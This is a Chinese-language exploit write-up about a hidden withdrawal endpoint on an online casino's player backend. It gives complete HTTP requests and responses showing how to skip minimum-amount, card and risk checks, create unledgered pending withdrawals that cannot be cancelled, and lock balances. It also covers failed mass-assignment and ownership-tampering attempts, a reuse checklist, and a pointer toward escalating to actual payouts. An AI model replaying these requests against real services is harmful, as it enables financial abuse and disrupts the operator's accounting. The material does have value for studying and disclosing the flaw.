# 影子提现接口 POST /api/proxy/user/withdraw-request（绕过校验 + 不写账本 → 待审单不可撤销）

目标形态：自研 casino 玩家端后端，Express 风格 JSON 信封 `{"data":..., "errors":[]}`，独立 `data/errors` === 前端走 `/api/proxy/*` 反代到 player backend。
入口：`POST https://<主域>/api/proxy/user/withdraw-request`（前端 bundle 只在同一路径上发 GET：`x=e=>(0,n.iq)(`${i}/user/withdraw-request`, e)`，POST 未在前端暴露）。

## 0. 前置条件

- 一个已登录玩家会话：`Cookie: access-token=<JWT/REDACTED>`。
- 账号 KYC 已通过（`approved` / `admin_approved`），钱包内有可提现余额（本环境为 RSC）。
- ALB/边缘层放行需要站点自身的 `Referer`/`Origin`；建议 `--noproxy '*'` 固定出口。

## 1. 对照组：标准提现接口有最低额校验

```http
POST /api/payment/fyntek/withdraw HTTP/1.1
Host: <主域>
Cookie: access-token=<REDACTED>
Content-Type: application/json

{"amount":1,"paymentMethod":"BASIC_CARD"}
```

```json
HTTP 400
{"errors":{"error":"RedeemAmountBelowMinimum","code":3169}}
```

结论：标准路径对 `amount=1` 强制最低额（本环境为 100 RSC），并强制 `paymentMethod`。
这是后面判定"影子接口绕过"的基线。

## 2. 主利用：影子接口对同一金额直接建单并扣余额

```http
POST /api/proxy/user/withdraw-request HTTP/1.1
Host: <主域>
Cookie: access-token=<REDACTED>
Content-Type: application/json

{"amount":1}
```

```json
HTTP 200
{"data":{
  "success":true,
  "withdrawalRequest":{
    "id":320,
    "userId":"6",
    "amount":1,
    "status":"Pending",
    "comment":null,
    "approvedAt":null,
    "confirmedAt":null
  },
  "updatedBalance":172.87
},"errors":[]}
```

判据：
- HTTP 200 且 `success=true`；
- 生成自增 `id`、`status=Pending`、`approvedAt`/`confirmedAt` 均为 `null`（未经任何审批环节）；
- 返回 `updatedBalance` 已下降 → 余额扣减是真实发生的，不只是建了个空单。

实测规模：同一账号连续建 id 320–327 共 8 笔（7×1 + 1×100 = 107 RSC），余额 173.87 → 66.87，跌至最低提现额 100 以下。

绕过清单（与标准路径逐项对照）：
| 校验项 | 标准接口 | 影子接口 |
|---|---|---|
| 最低提现金额 | 3169 强制 | 无（1 可建单） |
| paymentMethod 必填 | 是 | 否（不传也成功） |
| card 归属/有效性 | 校验 | 不校验（传了也忽略） |
| 通道选择/限额/风控 | 有 | 无 |
| 写 transaction 账本 | 是 | 否 |

## 3. 账本核对：影子单不进 transaction 表

```http
GET /api/proxy/user/transactions?limit=20&page=1 HTTP/1.1
Host: <主域>
Cookie: access-token=<REDACTED>
```

```json
{"totalTransactions":4}
```

4 条全部来自支付路径（42993 fyntek redeem / 42994 Offline redeem_refund / 42996 fyntek redeem / 42997 Offline redeem_refund），
320–327 这 8 笔影子单一条都不在。

这就是"扣款不成对"：`balance` 被减了，`transaction` 没有对应借方记录。

## 4. 不可撤销：标准取消接口找不到单据

```http
POST /api/proxy/user/reject/withdrawal HTTP/1.1
Host: <主域>
Cookie: access-token=<REDACTED>
Content-Type: application/json

{"withdrawalId":327}
```

```json
HTTP 400
{"errors":{"statusCode":400,"error":"TransactionNotFound","message":"Transaction not found","code":3009}}
```

- 6 并发全部 `3009`；
- 对照组：对标准支付路径创建的提现单（id 328）发同一请求 → 1×200 + 5×3039，余额正常退回。

即：取消逻辑按 `transaction` 定位单据，影子单不在该表 → 永远找不到 → 玩家侧无任何自助撤销手段，
余额被扣但既不发放也不退回，资金锁死。

## 5. 已证否的旁路（记录"此路不通"，避免重复投入）

1. 状态/审批字段批量赋值：
   - `{"amount":1,"status":"Approved"}`
   - `{"amount":1,"approvedAt":"2026-01-01T00:00:00Z","confirmedAt":"2026-01-01T00:00:00Z","status":"approved"}`
   - `{"amount":1,"comment":"pwn"}`
   → 三次回显均 `status=Pending`、`comment=null`、`approvedAt=null`；服务端只取 `amount`。
2. 越权指定归属：`{"amount":1,"userId":2}` → 记录仍属 `userId=6`，`userId` 取自会话。
3. 负数：`{"amount":-1}` → HTTP 400 `data/amount must be > 0`（说明只做了正数校验）。
4. 其它取消/删除路由一律 **HTTP 200 `{"data":null}`** —— 这是该前缀"未知路由"的统一回显，
   不代表成功；实测均不存在：
   - `POST /api/proxy/user/withdraw-request/cancel`
   - `POST /api/proxy/user/withdraw-request/reject`
   - `DELETE /api/proxy/user/withdraw-request?withdrawalId=<id>`
   - `POST /api/proxy/user/reject/withdraw-request`

## 6. 影响与边界

- 影响：登录玩家可绕过最低提现额、收款卡、通道与风控前置，把余额拆成任意小额待审单；
  由于不写账本且不可撤销，反复调用可把自己的可提现余额消耗至低于提现门槛（自助 DoS / 资金锁死），
  并给后台留下一批无账本依据的 pending 单（对账缺口，运营侧需人工介入清理）。
- 边界（必须如实表述）：**本条未产生任何资金下发/到账**。链路只走到"建单 + 扣余额"，
  `approvedAt/confirmedAt` 始终为 null，取消失败导致资金既不出也不回。
  评估影响时不要把"能建 pending 单"写成"可出金"。
- 后续若想继续推进到出款：需要后台侧审批/代付能力（本目标的后台面见同库 prizeriot bo-api 相关条目），
  单靠这条影子接口走不到放款。

## 7. 复用时的判据顺序

1. 先打标准接口取最低额错误码（确认规则存在）；
2. 再打影子接口同金额（确认绕过）；
3. 立刻读 `transactions` 确认是否落账本（决定后续是"可审批出金"还是"资金锁死"）；
4. 再试 `reject/withdrawal`（确认玩家侧可撤销性）；
5. 全程只用自有测试号，记录 id 区间、余额前后值作为证据。
